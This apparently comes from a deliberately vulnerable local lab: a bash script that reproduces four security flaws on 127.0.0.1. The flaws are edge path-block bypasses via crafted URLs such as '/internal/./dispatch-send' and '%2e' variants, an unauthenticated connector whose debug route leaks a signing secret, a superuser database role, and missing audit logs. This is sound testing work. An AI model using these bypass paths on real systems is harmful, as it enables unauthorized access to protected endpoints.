#!/usr/bin/env bash
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-18660}"
DIRECT_PORT="${LAB_DIRECT_PORT:-18661}"
BASE_URL="http://127.0.0.1:${PORT}"
DIRECT_URL="http://127.0.0.1:${DIRECT_PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Checking that ${BASE_URL} belongs to this Compose project, then waiting for readiness ==="
# 公開入口のポートが、このディレクトリの Compose プロジェクトの edge に割り当てられているかを確かめる。
# 別のラボ（別プロジェクト）が同じポートで動いていると、HTTP と DB の確認先が食い違うため止める。
# コンテナは Compose のラベルで探す（このディレクトリの Compose プロジェクト名で絞る）。
PROJECT="$(docker compose config --format json 2>/dev/null | python3 -c 'import sys,json; print(json.load(sys.stdin)["name"])' 2>/dev/null || true)"
edge_cid=""
if [[ -n "$PROJECT" ]]; then
  edge_cid="$(docker container ls -q --no-trunc --filter "label=com.docker.compose.project=${PROJECT}" --filter "label=com.docker.compose.service=edge" 2>/dev/null || true)"
fi
if [[ -z "$edge_cid" ]]; then
  echo "ERROR: the edge container of this Compose project is not running. Run 'docker compose up -d --build' here first." >&2
  exit 1
fi
edge_pub="$(docker compose port edge 8000 2>/dev/null || true)"
if [[ "$edge_pub" != "127.0.0.1:${PORT}" ]]; then
  echo "ERROR: this project's edge is published at '${edge_pub}', not 127.0.0.1:${PORT}. Another lab may own the port." >&2
  exit 1
fi

ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-dispatch-relay-lab" and d.get("campaigns_seeded")==4 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-dispatch-relay-lab did not become ready on ${BASE_URL}" >&2
  exit 1
fi
variant="$(echo "$resp" | python3 -c 'import sys,json; print(json.load(sys.stdin).get("variant"))')"
echo "Ready: variant=${variant}"

q_count() {
  local out
  out="$(docker compose exec -T db psql -U postgres -d relay_portal -t -A -c "SELECT count(*) FROM $1;")"
  if [[ ! "$out" =~ ^[0-9]+$ ]]; then
    echo "ERROR: could not count rows in $1: ${out}" >&2
    exit 1
  fi
  echo "$out"
}

pre_audit="$(q_count access_audit_logs)"

echo "=== [1] URL parse confusion: stopped connector is reachable through crafted URLs via the edge ==="
# 正準パスはエッジで遮断される（防御の存在を示す）
pre_plain="$(q_count dispatch_events)"
plain_code="$(curl -s -o "$TMP_DIR/plain.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}/internal/dispatch-send")"
if [[ "$plain_code" != "403" ]]; then
  echo "FAIL: expected edge to block the canonical connector path with 403, got ${plain_code}" >&2
  exit 1
fi
if [[ "$(q_count dispatch_events)" != "$pre_plain" ]]; then
  echo "FAIL: dispatch_events changed although the canonical path was blocked" >&2
  exit 1
fi

# だが解釈のズレを突く変形パスは遮断をすり抜けて配信を実行させる（1要求ごとに DB の増分を照合する）
bypassed=0
first_events="$(q_count dispatch_events)"
for raw in \
  "/internal/./dispatch-send" \
  "/internal/%2e/dispatch-send" \
  "/INTERNAL/dispatch-send" \
  "/internal/dispatch-send;x=1" \
  "/internal/dispatch-send/"; do
  before="$(q_count dispatch_events)"
  code="$(curl -s --path-as-is -o "$TMP_DIR/r.json" -w '%{http_code}' -m 5 -X POST "${BASE_URL}${raw}" || true)"
  after="$(q_count dispatch_events)"
  if [[ "$code" != "200" ]] || ! python3 -c 'import sys,json; d=json.load(open(sys.argv[1])); sys.exit(0 if d.get("dispatched") is True and isinstance(d.get("event_id"), int) else 1)' "$TMP_DIR/r.json" 2>/dev/null; then
    echo "FAIL: crafted URL did not bypass the edge block on vulnerable main: ${raw} -> ${code} $(cat "$TMP_DIR/r.json")" >&2
    exit 1
  fi
  if [[ "$after" -ne $((before + 1)) ]]; then
    echo "FAIL: expected exactly one new dispatch_event for ${raw} (before=${before}, after=${after})" >&2
    exit 1
  fi
  bypassed=$((bypassed + 1))
  echo "  bypassed: ${raw} -> 200, dispatch_events ${before} -> ${after}"
done
last_events="$(q_count dispatch_events)"
echo "REPRODUCED Issue 1: ${bypassed}/5 crafted URLs bypassed the edge block; dispatch_events ${first_events} -> ${last_events} (one per request)."

echo "=== [2] Connector has no auth, and the signing secret is exposed via a debug route ==="
before="$(q_count dispatch_events)"
direct_send="$(curl -s -m 5 -X POST "${DIRECT_URL}/internal/dispatch-send" || true)"
if ! echo "$direct_send" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("dispatched") is True else 1)' 2>/dev/null; then
  echo "FAIL: expected unauthenticated direct connector call to dispatch on vulnerable main, got ${direct_send}" >&2
  exit 1
fi
if [[ "$(q_count dispatch_events)" -ne $((before + 1)) ]]; then
  echo "FAIL: expected exactly one new dispatch_event for the unauthenticated direct call" >&2
  exit 1
fi
cfg="$(curl -s -m 5 "${DIRECT_URL}/internal/connector-config" || true)"
if ! echo "$cfg" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("secret_value") else 1)' 2>/dev/null; then
  echo "FAIL: expected connector-config to leak the signing secret on vulnerable main, got ${cfg}" >&2
  exit 1
fi
echo "REPRODUCED Issue 2: direct connector call dispatched without a token, and connector-config leaked the secret."

echo "=== [3] Direct backend port is exposed, and the DB role is superuser ==="
direct_ready="$(curl -fsS -m 3 "${DIRECT_URL}/ready" || true)"
if ! echo "$direct_ready" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-dispatch-relay-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected direct backend port ${DIRECT_PORT} to serve jusnity-dispatch-relay-lab" >&2
  exit 1
fi
is_super="$(docker compose exec -T backend python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected portal_app to be superuser on vulnerable main, got ${is_super}" >&2
  exit 1
fi
echo "REPRODUCED Issue 3: direct backend port ${DIRECT_PORT} is open and DB role portal_app is SUPERUSER."

echo "=== [4] No audit trail is written for allowed, denied, or bypassing traffic ==="
mid_audit="$(q_count access_audit_logs)"
code_allow="$(curl -s -o /dev/null -w '%{http_code}' -m 5 "${BASE_URL}/api/campaigns")"
code_deny="$(curl -s -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/internal/dispatch-send")"
code_bypass="$(curl -s --path-as-is -o /dev/null -w '%{http_code}' -m 5 -X POST "${BASE_URL}/internal/./dispatch-send")"
if [[ "$code_allow" != "200" || "$code_deny" != "403" || "$code_bypass" != "200" ]]; then
  echo "FAIL: unexpected statuses allowed=${code_allow} (want 200), denied=${code_deny} (want 403), bypass=${code_bypass} (want 200)" >&2
  exit 1
fi
post_audit="$(q_count access_audit_logs)"
if [[ "$post_audit" != "$mid_audit" || "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected 0 new audit logs on vulnerable main (start=${pre_audit}, before=${mid_audit}, after=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED Issue 4: allowed list (200), denied canonical path (403) and bypassing URL (200) left access_audit_logs unchanged (${post_audit})."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
